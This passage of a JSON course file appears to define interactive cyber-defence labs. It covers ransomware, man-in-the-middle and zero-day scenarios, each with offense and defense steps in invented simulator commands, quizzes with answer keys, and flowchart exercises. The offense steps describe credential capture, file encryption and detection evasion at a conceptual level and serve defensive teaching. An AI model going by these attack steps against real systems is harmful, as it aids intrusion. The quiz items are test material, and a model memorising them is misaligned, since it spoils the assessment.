      "command": "encrypt-files --target=monitor-server",
      "command info": "Locks the employee's files with encryption so they can no longer be opened without a key. Then, extends the encryption to the shared file server so more of the organization's files are locked.",
      "activity log": "Employee files encrypted & File server files locked",
      "dashboard": "The employee's files are ENCRYPTED and unreadable. The file server is LOCKED."
     },
     {
      "step": 3,
      "action": "Show ransom",
      "actor": "Outsider",
      "tools": [
       "Employee Computer"
      ],
      "technique": "Extortion",
      "command": "display-message --target=computer",
      "command info": "Displays a message on the screen so the employee knows the files are being held for ransom.",
      "activity log": "Ransom note displayed",
      "dashboard": "A ransom note appeared on the screen."
     },
     {
      "step": 4,
      "action": "Demand payment",
      "actor": "Outsider",
      "tools": [
       "Employee Computer"
      ],
      "technique": "Extortion",
      "command": "request-payment --target=computer",
      "command info": "Demands payment in exchange for the decryption key so the Outsider can try to profit from the attack.",
      "activity log": "Payment demand sent",
      "dashboard": "A payment demand was issued."
     },
     {
      "step": 5,
      "action": "Threaten deletion",
      "actor": "Outsider",
      "tools": [
       "Employee Computer"
      ],
      "technique": "Psychological Pressure",
      "command": "send-threat --target=computer",
      "command info": "Sets a deadline and threatens permanent file loss so the organization feels pressured to pay quickly.",
      "activity log": "Deadline threat sent",
      "dashboard": "A countdown threat was issued."
     },
     {
      "step": 6,
      "action": "Review impact",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Impact Assessment",
      "command": "show-impact --target=dashboard",
      "command info": "Displays the overall damage so the Outsider can see how much data is locked.",
      "activity log": "Ransomware impact displayed",
      "dashboard": "Files across the organization are locked."
     }
    ],
    "completion": [
     "Deliver ransomware & Run",
     "Encrypt files & Lock file",
     "Show ransom",
     "Demand payment",
     "Threaten deletion",
     "Review impact"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Isolate infected & Stop file",
      "actor": "IT Manager & Security Analyst",
      "tools": [
       "Isolation Console",
       "Encryption Monitor",
       "Security Analyst"
      ],
      "technique": "Containment & Process Termination",
      "command": "isolate-hosts --target=console-monitor",
      "command info": "Disconnects the infected computer from the network so the ransomware cannot reach shared files. Then, stops the ransomware process immediately so it cannot lock any more files.",
      "activity log": "Infected computer isolated & Ransomware process stopped & Security Analyst secured",
      "dashboard": "The infected computer is ISOLATED. File encryption has STOPPED."
     },
     {
      "step": 2,
      "action": "Remove ransomware & Restore",
      "actor": "Security Analyst & Backup Administrator",
      "tools": [
       "Ransomware Tool",
       "Backup System",
       "IT Manager"
      ],
      "technique": "Malware Removal & Data Recovery",
      "command": "remove-malware --target=tool-backup",
      "command info": "Removes the ransomware program from the computer so it cannot run again. Then, restores the locked files from a clean backup so the organization does not need to pay the ransom.",
      "activity log": "Ransomware removed & Files restored from backup & IT Manager secured",
      "dashboard": "The ransomware is REMOVED. Employee files are RESTORED."
     },
     {
      "step": 3,
      "action": "Check backup",
      "actor": "Backup Administrator",
      "tools": [
       "Recovery Console",
       "Backup Administrator"
      ],
      "technique": "Backup Verification",
      "command": "verify-backup --target=console",
      "command info": "Checks the restored files so defenders can confirm the recovered data is complete and correct.",
      "activity log": "Backup integrity checked & Backup Administrator secured",
      "dashboard": "Restored files are VERIFIED."
     },
     {
      "step": 4,
      "action": "Report incident",
      "actor": "IT Manager",
      "tools": [
       "Incident Response Console"
      ],
      "technique": "Incident Reporting",
      "command": "report-incident --target=console",
      "command info": "Records the ransomware incident so it can be investigated and used to improve future defenses.",
      "activity log": "Ransomware incident reported",
      "dashboard": "The incident was recorded."
     },
     {
      "step": 5,
      "action": "Patch entry",
      "actor": "IT Manager",
      "tools": [
       "Employee Computer"
      ],
      "technique": "Vulnerability Patching",
      "command": "apply-patch --target=computer",
      "command info": "Fixes the weakness the ransomware used to get in so the same entry point cannot be reused.",
      "activity log": "Entry point patched",
      "dashboard": "The entry point is FIXED."
     },
     {
      "step": 6,
      "action": "Confirm recovery",
      "actor": "Backup Administrator",
      "tools": [
       "Recovery Console"
      ],
      "technique": "Recovery Verification",
      "command": "verify-system --target=console",
      "command info": "Performs a final check so defenders can confirm all files and systems are fully recovered.",
      "activity log": "Final recovery check completed",
      "dashboard": "The organization is RECOVERED."
     }
    ],
    "completion": [
     "Isolate infected & Stop file",
     "Remove ransomware & Restore",
     "Check backup",
     "Report incident",
     "Patch entry",
     "Confirm recovery"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What does ransomware do to a victim's files?",
      "options": {
       "A": "Locks them with encryption until a ransom is paid",
       "B": "Deletes them permanently right away",
       "C": "Makes them run faster",
       "D": "Backs them up automatically"
      },
      "answer": "A"
     },
     {
      "q": "Why should an infected computer be isolated quickly?",
      "options": {
       "A": "To stop the ransomware from reaching shared files",
       "B": "To let it keep encrypting files",
       "C": "To speed up the ransom payment",
       "D": "To give it more network access"
      },
      "answer": "A"
     },
     {
      "q": "What allows an organization to recover files without paying a ransom?",
      "options": {
       "A": "Restoring from a clean backup",
       "B": "Paying the attacker immediately",
       "C": "Deleting all files",
       "D": "Ignoring the ransom note"
      },
      "answer": "A"
     },
     {
      "q": "Why should backups be checked after restoring files?",
      "options": {
       "A": "To confirm the recovered data is complete and correct",
       "B": "To make the ransomware run again",
       "C": "To lock the files again",
       "D": "To send the backup to the attacker"
      },
      "answer": "A"
     },
     {
      "q": "Why does the security team patch the entry point after removing ransomware?",
      "options": {
       "A": "So the same weakness cannot be used again",
       "B": "So the ransomware note disappears",
       "C": "So the backup is deleted",
       "D": "So the computer stays isolated forever"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Ransomware",
      "definition": "Malware that locks files with encryption until a ransom is paid"
     },
     {
      "term": "Backup Restore",
      "definition": "Recovering locked files from a clean saved copy"
     },
     {
      "term": "Containment",
      "definition": "Isolating an infected computer to stop further damage"
     }
    ],
    "shortQuestions": [
     "Why is ransomware especially damaging compared to other malware?",
     "Why do backups make ransomware attacks less effective?",
     "Why should an infected computer be isolated before anything else is done?"
    ]
   }
  },
  {
   "id": "WK-7-L2",
   "title": "MAN-IN-THE-MIDDLE (MITM): CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Employee",
    "Security Analyst",
    "Network Administrator",
    "Wi-Fi Interceptor",
    "Public Wi-Fi Network",
    "Employee Laptop",
    "Login Portal",
    "Network Monitor",
    "Encryption Tool",
    "VPN Console",
    "Certificate Checker",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Man-in-the-Middle Scenario",
    "description": "This lab walks through a Man-in-the-Middle scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider sets up a fake Wi-Fi network, intercepts an employee's traffic on public Wi-Fi, and captures login information as it travels to a website. Defense: the security team detects the fake network, warns the employee, turns on a VPN and encryption, checks website certificates, and resets any exposed credentials. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Set up fake Wi-Fi → execute create-fake-network --name=free-wifi → use the result to advance the attack.",
     "Step 2: Wait for connection → execute wait-for-connection --target=employee-laptop → use the result to advance the attack.",
     "Step 3: Intercept traffic → execute intercept-traffic --target=network → use the result to advance the attack.",
     "Step 4: Capture login data → execute capture-data --type=login-credentials → use the result to advance the attack.",
     "Step 5: Read unencrypted data → execute read-traffic --type=plaintext → use the result to advance the attack.",
     "Step 6: Alter data in transit → execute modify-data --target=session → use the result to advance the attack.",
     "Step 7: Impersonate website → execute spoof-website --target=login-portal → use the result to advance the attack.",
     "Step 8: Review stolen data → execute show-impact --type=mitm → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Detect fake network → execute scan-networks --type=suspicious → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Warn employee → execute send-alert --type=unsafe-network → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Turn on VPN → execute enable-vpn --target=employee-laptop → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Check website certificate → execute verify-certificate --target=login-portal → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Encrypt connection → execute enable-encryption --type=connection → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Block suspicious network → execute block-network --type=fake-wifi → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Reset compromised credentials → execute reset-credentials --target=employee → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Confirm secure connection → execute verify-connection --type=final → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Set & Wait",
      "actor": "Outsider",
      "tools": [
       "Wi-Fi Interceptor",
       "Public Wi-Fi Network",
       "Employee"
      ],
      "technique": "Network Spoofing & Passive Waiting",
      "command": "create-fake --target=interceptor-network",
      "command info": "Creates a fake wireless network with an inviting name so nearby people connect to it by mistake. Then, waits for the employee's laptop to connect so the Outsider can start intercepting traffic.",
      "activity log": "Fake Wi-Fi network created & Employee connection detected & Employee checked",
      "dashboard": "A fake free Wi-Fi network is broadcasting. The employee's laptop connected to the fake network."
     },
     {
      "step": 2,
      "action": "Intercept traffic & Capture login",
      "actor": "Outsider",
      "tools": [
       "Wi-Fi Interceptor"
      ],
      "technique": "Traffic Interception & Credential Capture",
      "command": "intercept-traffic --target=interceptor",
      "command info": "Positions itself between the laptop and the internet so all traffic passes through the Outsider first. Then, captures login information sent over the intercepted connection so it can be reused later.",
      "activity log": "Network traffic intercepted, Login credentials captured",
      "dashboard": "Traffic is passing through the Outsider's device. The employee's login credentials were captured."
     },
     {
      "step": 3,
      "action": "Read unencrypted",
      "actor": "Outsider",
      "tools": [
       "Network Monitor"
      ],
      "technique": "Eavesdropping",
      "command": "read-traffic --target=monitor",
      "command info": "Reads any traffic that is not encrypted so the Outsider can see the data in plain, readable form.",
      "activity log": "Unencrypted traffic read",
      "dashboard": "Unprotected data was read in plain text."
     },
     {
      "step": 4,
      "action": "Alter data",
      "actor": "Outsider",
      "tools": [
       "Wi-Fi Interceptor"
      ],
      "technique": "Data Tampering",
      "command": "modify-data --target=interceptor",
      "command info": "Changes data as it passes through the intercepted connection so the session can be manipulated.",
      "activity log": "Session data modified",
      "dashboard": "Session data was altered without detection."
     },
     {
      "step": 5,
      "action": "Impersonate website",
      "actor": "Outsider",
      "tools": [
       "Login Portal"
      ],
      "technique": "Website Spoofing",
      "command": "spoof-website --target=portal",
      "command info": "Shows a fake version of the login page so the employee unknowingly enters details to the Outsider.",
      "activity log": "Login page spoofed",
      "dashboard": "The employee interacted with a spoofed login page."
     },
     {
      "step": 6,
      "action": "Review stolen",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Impact Assessment",
      "command": "show-impact --target=dashboard",
      "command info": "Displays everything captured during the intercepted session so the Outsider can see what was stolen.",
      "activity log": "Intercepted data reviewed",
      "dashboard": "Sensitive employee data was stolen."
     }
    ],
    "completion": [
     "Set & Wait",
     "Intercept traffic & Capture login",
     "Read unencrypted",
     "Alter data",
     "Impersonate website",
     "Review stolen"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Detect fake & Warn employee",
      "actor": "Security Analyst",
      "tools": [
       "Network Monitor",
       "Employee Laptop",
       "Security Analyst"
      ],
      "technique": "Network Scanning & User Alerting",
      "command": "scan-networks --target=monitor-laptop",
      "command info": "Scans nearby wireless networks so a fake or duplicate network name can be identified. Then, warns the employee about the unsafe network so they can disconnect before more data is exposed.",
      "activity log": "Suspicious network scan completed & Unsafe network warning sent & Security Analyst secured",
      "dashboard": "A fake Wi-Fi network was detected. The employee was warned about the unsafe network."
     },
     {
      "step": 2,
      "action": "Turn & Check website",
      "actor": "Network Administrator & Security Analyst",
      "tools": [
       "VPN Console",
       "Certificate Checker",
       "Network Administrator"
      ],
      "technique": "Traffic Encryption & Certificate Verification",
      "command": "enable-vpn --target=console-checker",
      "command info": "Encrypts the laptop's traffic through a VPN so it cannot be read even if intercepted. Then, checks the website's security certificate so a spoofed or fake login page can be identified.",
      "activity log": "VPN enabled on laptop & Website certificate checked & Network Administrator secured",
      "dashboard": "The VPN is now ACTIVE. The login page certificate was found to be invalid."
     },
     {
      "step": 3,
      "action": "Encrypt connection",
      "actor": "Network Administrator",
      "tools": [
       "Encryption Tool"
      ],
      "technique": "Connection Encryption",
      "command": "enable-encryption --target=tool",
      "command info": "Turns on encryption for the connection so data cannot be read even if it is intercepted again.",
      "activity log": "Connection encryption enabled",
      "dashboard": "The connection is now ENCRYPTED."
     },
     {
      "step": 4,
      "action": "Block suspicious",
      "actor": "Network Administrator",
      "tools": [
       "Wi-Fi Interceptor"
      ],
      "technique": "Network Blocking",
      "command": "block-network --target=interceptor",
      "command info": "Blocks devices from connecting to the fake network so no one else is tricked into joining it.",
      "activity log": "Fake network blocked",
      "dashboard": "The fake Wi-Fi network is BLOCKED."
     },
     {
      "step": 5,
      "action": "Reset compromised",
      "actor": "Security Analyst",
      "tools": [
       "Login Portal"
      ],
      "technique": "Credential Reset",
      "command": "reset-credentials --target=portal",
      "command info": "Resets the exposed login information so the captured credentials can no longer be used.",
      "activity log": "Employee credentials reset",
      "dashboard": "The employee's credentials are RESET."
     },
     {
      "step": 6,
      "action": "Confirm secure",
      "actor": "Network Administrator",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Connection Verification",
      "command": "verify-connection --target=dashboard",
      "command info": "Performs a final check so defenders can confirm the employee's connection is now safe and encrypted.",
      "activity log": "Final connection check completed",
      "dashboard": "The connection is SECURE."
     }
    ],
    "completion": [
     "Detect fake & Warn employee",
     "Turn & Check website",
     "Encrypt connection",
     "Block suspicious",
     "Reset compromised",
     "Confirm secure"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What is a Man-in-the-Middle attack?",
      "options": {
       "A": "An attacker secretly sits between a user and a website to intercept data",
       "B": "A type of strong password",
       "C": "A method of backing up files",
       "D": "A way to patch software"
      },
      "answer": "A"
     },
     {
      "q": "Why did the employee connect to the fake Wi-Fi network?",
      "options": {
       "A": "It looked like a normal free public network",
       "B": "It required a password to join",
       "C": "It was inside the office building",
       "D": "IT set it up for them"
      },
      "answer": "A"
     },
     {
      "q": "What tool encrypts traffic so it cannot be read even on unsafe Wi-Fi?",
      "options": {
       "A": "A VPN",
       "B": "A backup system",
       "C": "A badge reader",
       "D": "A common password list"
      },
      "answer": "A"
     },
     {
      "q": "What helps confirm a login page is genuine and not spoofed?",
      "options": {
       "A": "Checking the website's security certificate",
       "B": "Checking the page's color scheme",
       "C": "Checking how fast the page loads",
       "D": "Checking the number of ads"
      },
      "answer": "A"
     },
     {
      "q": "What should happen to credentials that were captured during an attack?",
      "options": {
       "A": "They should be reset",
       "B": "They should be reused",
       "C": "They should be shared with the network",
       "D": "They should be ignored"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Man-in-the-Middle",
      "definition": "An attacker secretly intercepting communication between two parties"
     },
     {
      "term": "VPN",
      "definition": "A tool that encrypts a connection to keep data private"
     },
     {
      "term": "Certificate Check",
      "definition": "Verifying a website is genuine before trusting it"
     }
    ],
    "shortQuestions": [
     "Why is public Wi-Fi risky for sending sensitive information?",
     "How does a VPN help protect data on an unsafe network?",
     "Why should exposed login credentials be reset after an attack?"
    ]
   }
  },
  {
   "id": "WK-7-L3",
   "title": "ZERO-DAY EXPLOITS: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Security Analyst",
    "IT Manager",
    "Vendor",
    "Vulnerability Scanner",
    "Employee Computer",
    "Software Center",
    "Network Monitor",
    "Patch Server",
    "Isolation Console",
    "Incident Response Console",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Zero-day Exploit Scenario",
    "description": "This lab walks through a Zero-day Exploit scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider finds a previously unknown software weakness, tests it, and uses it to gain access before a fix exists. Defense: the security team detects unusual activity, isolates the affected computer, reports the weakness to the vendor, applies a temporary fix, and installs the official patch once released. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Search for unknown weakness → execute search-vulnerability --type=unknown → use the result to advance the attack.",
     "Step 2: Test the weakness → execute test-exploit --target=software → use the result to advance the attack.",
     "Step 3: Confirm weakness works → execute confirm-exploit --target=software → use the result to advance the attack.",
     "Step 4: Attack the software → execute run-exploit --target=employee-computer → use the result to advance the attack.",
     "Step 5: Gain access → execute gain-access --target=computer → use the result to advance the attack.",
     "Step 6: Avoid detection → execute evade-detection --method=unknown-signature → use the result to advance the attack.",
     "Step 7: Explore the system → execute explore-system --target=computer → use the result to advance the attack.",
     "Step 8: Review impact → execute show-impact --type=zero-day → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Detect unusual activity → execute monitor-network --type=unusual-behavior → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Isolate affected computer → execute isolate-hosts --type=affected → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Report to vendor → execute report-vulnerability --target=vendor → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Apply temporary fix → execute apply-workaround --target=software → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Wait for official patch → execute check-patch-status --target=vendor → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Install patch → execute install-patch --target=software → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Scan for reinfection → execute scan-system --type=post-patch → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Confirm system secure → execute verify-system --type=final → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Search & Test weakness",
      "actor": "Outsider",
      "tools": [
       "Vulnerability Scanner",
       "Vendor"
      ],
      "technique": "Zero-day Discovery & Exploit Testing",
      "command": "search-vulnerability --target=scanner",
      "command info": "Searches software for a weakness that has not yet been found or fixed by the vendor. Then, tests whether the weakness can actually be used so the Outsider knows the attack will work.",
      "activity log": "Unknown weakness search completed, Exploit test completed & Vendor checked",
      "dashboard": "An unknown software weakness was found. The weakness appears usable."
     },
     {
      "step": 2,
      "action": "Confirm weakness & Attack software",
      "actor": "Outsider",
      "tools": [
       "Vulnerability Scanner",
       "Employee Computer"
      ],
      "technique": "Exploit Confirmation & Zero-day Exploitation",
      "command": "confirm-exploit --target=scanner-computer",
      "command info": "Confirms the exploit works reliably so the Outsider can use it with confidence. Then, runs the exploit against the target software so the Outsider can break in before a fix exists.",
      "activity log": "Exploit confirmed & Exploit executed",
      "dashboard": "The exploit is confirmed to work. The exploit was run successfully."
     },
     {
      "step": 3,
      "action": "Gain access",
      "actor": "Outsider",
      "tools": [
       "Employee Computer"
      ],
      "technique": "Unauthorized Access",
      "command": "gain-access --target=computer",
      "command info": "Uses the successful exploit to gain access to the computer so the Outsider can act inside the system.",
      "activity log": "Access gained through exploit",
      "dashboard": "The Outsider has access to the computer."
     },
     {
      "step": 4,
      "action": "Avoid detection",
      "actor": "Outsider",
      "tools": [
       "Network Monitor"
      ],
      "technique": "Evasion",
      "command": "evade-detection --target=monitor",
      "command info": "Avoids known detection patterns so security tools that look for known threats do not notice the attack.",
      "activity log": "Detection evasion attempted",
      "dashboard": "The activity went unnoticed by existing defenses."
     },
     {
      "step": 5,
      "action": "Explore system",
      "actor": "Outsider",
      "tools": [
       "Employee Computer"
      ],
      "technique": "System Exploration",
      "command": "explore-system --target=computer",
      "command info": "Looks around the compromised computer so the Outsider can learn what data and access are available.",
      "activity log": "System exploration completed",
      "dashboard": "Sensitive information was found on the computer."
     },
     {
      "step": 6,
      "action": "Review impact",
      "actor": "Outsider",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Impact Assessment",
      "command": "show-impact --target=dashboard",
      "command info": "Displays the overall impact so the Outsider can see how much access and information was obtained.",
      "activity log": "Zero-day impact displayed",
      "dashboard": "The computer was compromised using an unknown weakness."
     }
    ],
    "completion": [
     "Search & Test weakness",
     "Confirm weakness & Attack software",
     "Gain access",
     "Avoid detection",
     "Explore system",
     "Review impact"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Detect unusual & Isolate affected",
      "actor": "Security Analyst & IT Manager",
      "tools": [
       "Network Monitor",
       "Isolation Console",
       "Security Analyst"
      ],
      "technique": "Behavioral Monitoring & Containment",
      "command": "monitor-network --target=monitor-console",
      "command info": "Watches for unusual behavior instead of known threats so an unknown, never-seen-before attack can still be noticed. Then, disconnects the affected computer so the unknown exploit cannot be used to reach other systems.",
      "activity log": "Unusual behavior scan completed & Affected computer isolated & Security Analyst secured",
      "dashboard": "Unusual activity was detected on a computer. The affected computer is ISOLATED."
     },
     {
      "step": 2,
      "action": "Report vendor & Apply temporary",
      "actor": "Security Analyst & IT Manager",
      "tools": [
       "Incident Response Console",
       "Software Center",
       "IT Manager"
      ],
      "technique": "Vulnerability Disclosure & Workaround",
      "command": "report-vulnerability --target=console-center",
      "command info": "Reports the newly found weakness to the software vendor so an official fix can be developed. Then, applies a temporary setting change so the weakness is harder to use while waiting for an official patch.",
      "activity log": "Vulnerability reported to vendor & Temporary workaround applied & IT Manager secured",
      "dashboard": "The vendor was notified of the weakness. A temporary fix is now in place."
     },
     {
      "step": 3,
      "action": "Wait",
      "actor": "IT Manager",
      "tools": [
       "Software Center"
      ],
      "technique": "Patch Tracking",
      "command": "check-patch --target=center",
      "command info": "Checks whether the vendor has released an official fix so the temporary workaround can be replaced.",
      "activity log": "Patch status checked",
      "dashboard": "The vendor released an official patch."
     },
     {
      "step": 4,
      "action": "Install patch",
      "actor": "IT Manager",
      "tools": [
       "Patch Server"
      ],
      "technique": "Vulnerability Patching",
      "command": "install-patch --target=server",
      "command info": "Installs the official fix so the previously unknown weakness is permanently closed.",
      "activity log": "Official patch installed",
      "dashboard": "The weakness is now FIXED."
     },
     {
      "step": 5,
      "action": "Scan",
      "actor": "Security Analyst",
      "tools": [
       "Vulnerability Scanner"
      ],
      "technique": "Post-Patch Scanning",
      "command": "scan-system --target=scanner",
      "command info": "Scans the computer after patching so defenders can confirm no lingering access remains from the earlier attack.",
      "activity log": "Post-patch scan completed",
      "dashboard": "No remaining threats were found."
     },
     {
      "step": 6,
      "action": "Confirm system",
      "actor": "IT Manager",
      "tools": [
       "Security Dashboard"
      ],
      "technique": "Recovery Verification",
      "command": "verify-system --target=dashboard",
      "command info": "Performs a final check so defenders can confirm the computer is fully secure.",
      "activity log": "Final security check completed",
      "dashboard": "The computer is SECURE."
     }
    ],
    "completion": [
     "Detect unusual & Isolate affected",
     "Report vendor & Apply temporary",
     "Wait",
     "Install patch",
     "Scan",
     "Confirm system"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What is a zero-day exploit?",
      "options": {
       "A": "An attack that uses a software weakness before it is publicly known or fixed",
       "B": "A password guessing attack",
       "C": "A backup failure",
       "D": "A phishing email"
      },
      "answer": "A"
     },
     {
      "q": "Why is a zero-day attack hard to stop with normal tools?",
      "options": {
       "A": "The weakness is unknown, so there is no existing fix or detection rule for it",
       "B": "It only affects old computers",
       "C": "It requires a password to work",
       "D": "It always comes through email"
      },
      "answer": "A"
     },
     {
      "q": "What should be done after finding unusual activity from an unknown cause?",
      "options": {
       "A": "Isolate the affected computer",
       "B": "Ignore it since the cause is unknown",
       "C": "Give it more access",
       "D": "Wait a few weeks before responding"
      },
      "answer": "A"
     },
     {
      "q": "Why should a newly found weakness be reported to the software vendor?",
      "options": {
       "A": "So the vendor can create an official fix",
       "B": "So the exploit can be sold",
       "C": "So the weakness stays secret",
       "D": "So the computer stays isolated forever"
      },
      "answer": "A"
     },
     {
      "q": "What should be done once the vendor releases an official patch?",
      "options": {
       "A": "Install the patch to close the weakness for good",
       "B": "Remove the temporary workaround only",
       "C": "Ignore the patch",
       "D": "Wait for another attack first"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Zero-day Exploit",
      "definition": "An attack using a weakness that is not yet publicly known or fixed"
     },
     {
      "term": "Workaround",
      "definition": "A temporary fix used until an official patch is released"
     },
     {
      "term": "Vulnerability Disclosure",
      "definition": "Reporting a newly found weakness to the software vendor"
     }
    ],
    "shortQuestions": [
     "Why are zero-day exploits harder to defend against than known threats?",
     "Why is a temporary workaround useful while waiting for an official patch?",
     "Why should behavioral monitoring be used in addition to known-threat detection?"
    ]
   }
  }
 ],
 "flowcharts": {
  "Week1-Flowchart": {
   "toolbox": [
    "Start",
    "End",
    "Doctor",
    "Access Control Panel",
    "Patient Records Server",
    "Audit Log System",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "CIA Triad: Cybersecurity Algorithm",
   "algorithmIntro": "A doctor needs to access a patient's medical record. The doctor requests the record through the hospital's Access Control Panel. The system checks whether the doctor is authorized to see this record. If the doctor is not authorized, the request is denied and nothing more happens. If the doctor is authorized, the record is opened from the Patient Records Server and the access is written to the Audit Log System so there is always a record of who viewed what.",
   "flowchartTitle": "CIA Triad: Cybersecurity Flowchart",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "Add the Doctor>>1: Select Doctor and place it after Start.>>2: Connect Start → Doctor: Line Type: Arrow Connection Line>>3: Add text: Request Patient Record"
    },
    {
     "step": 3,
     "title": "Check Authorization (Decision)>>1: Select Access Control Panel and place it after Doctor.>>2: Connect Doctor → Access Control Panel: Line Type: Arrow Connection Line>>3: Add text: Check Authorization>>4: Select Decision/Diamond and place it after Access Control Panel.>>5: Connect Access Control Panel → Decision/Diamond: Line Type: Arrow Connection Line>>6: Add text: Authorized?"
    },
    {
     "step": 4,
     "title": "If NOT Authorized>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Access Denied"
    },
    {
     "step": 5,
     "title": "If Authorized>>1: Select Patient Records Server and place it after the decision — this is the YES path.>>2: Connect YES → Patient Records Server: Line Type: YES Connection Line>>3: Add text: Open Patient Record"
    },
    {
     "step": 6,
     "title": "Log the Access>>1: Select Audit Log System and place it after Patient Records Server.>>2: Connect Patient Records Server → Audit Log System: Line Type: Arrow Connection Line>>3: Add text: Record Access in Audit Log"
    },
    {
     "step": 7,
     "title": "Finish the Flowchart>>1: Select End and place it after Audit Log System.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → Doctor → Access Control Panel → Authorized? → (Access Denied) or (Open Record → Audit Log) → End"
  },
  "Week2-Flowchart": {
   "toolbox": [
    "Start",
    "End",
    "User",
    "Computer/Laptop",
    "Fingerprint Scanner",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "User Authentication: Cybersecurity Algorithm",
   "algorithmIntro": "A user wants to log in on a computer. The user enters a username and password. The system checks whether these login details are correct. If the details are wrong, the login fails and the process stops. If the details are correct, the system scans the user's fingerprint to confirm their identity before finally granting access.",
   "flowchartTitle": "User Authentication: Cybersecurity Flowchart",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "Add the User>>1: Select User and place it after Start.>>2: Connect Start → User: Line Type: Arrow Connection Line>>3: Add text: Start Login"
    },
    {
     "step": 3,
     "title": "Enter Login Details (Decision)>>1: Select Computer/Laptop and place it after User.>>2: Connect User → Computer/Laptop: Line Type: Arrow Connection Line>>3: Add text: Enter Username and Password>>4: Select Decision/Diamond and place it after Computer/Laptop.>>5: Connect Computer/Laptop → Decision/Diamond: Line Type: Arrow Connection Line>>6: Add text: Login Details Correct?"
    },
    {
     "step": 4,
     "title": "If Login is WRONG>>1: Select Display/Screen and place it after the decision — this is the NO path.>>2: Connect NO → Display/Screen: Line Type: NO Connection Line>>3: Add text: Login Failed"
    },
    {
     "step": 5,
     "title": "If Login is CORRECT>>1: Select Fingerprint Scanner and place it after the decision — this is the YES path.>>2: Connect YES → Fingerprint Scanner: Line Type: YES Connection Line>>3: Add text: Scan Fingerprint"
    },
    {
     "step": 6,
     "title": "Grant Access>>1: Select Display/Screen and place it after Fingerprint Scanner.>>2: Connect Fingerprint Scanner → Display/Screen: Line Type: Arrow Connection Line>>3: Add text: Access Granted"
    },
    {
     "step": 7,
     "title": "Finish the Flowchart>>1: Select End and place it after the final results.>>2: Connect all final results → End: Line Type: Arrow Connection Line"
    }
   ],
   "finalCheck": "Start → User → Computer → Login Correct? → (Login Failed) or (Scan Fingerprint → Access Granted) → End"
  },
  "Week3-Flowchart": {
   "toolbox": [
    "Start",
    "End",
    "User",
    "Email",
    "Process/Step",
    "Decision/Diamond",
    "Display/Screen",
    "Arrow Connection Line",
    "YES Connection Line",
    "NO Connection Line"
   ],
   "title": "Phishing Email: Cybersecurity Decision Algorithm",
   "algorithmIntro": "A user receives an email asking them to click a link and confirm their account details. The message feels urgent and may be a phishing attempt. Before clicking anything, the user checks the sender's address and the link. If the email looks suspicious, the user must not click the link and should report it. If the email looks safe, the user can continue and visit the official website directly instead of clicking the link.",
   "flowchartTitle": "Phishing Email: Think Before You Click",
   "steps": [
    {
     "step": 1,
     "title": "Place Start>>1: Select Start and place it anywhere on the stage to begin your flowchart."
    },
    {
     "step": 2,
     "title": "Add the User>>1: Select User and place it after Start.>>2: Connect Start → User: Line Type: Arrow Connection Line>>3: Add text: Receive Email"
    },
    {
     "step": 3,
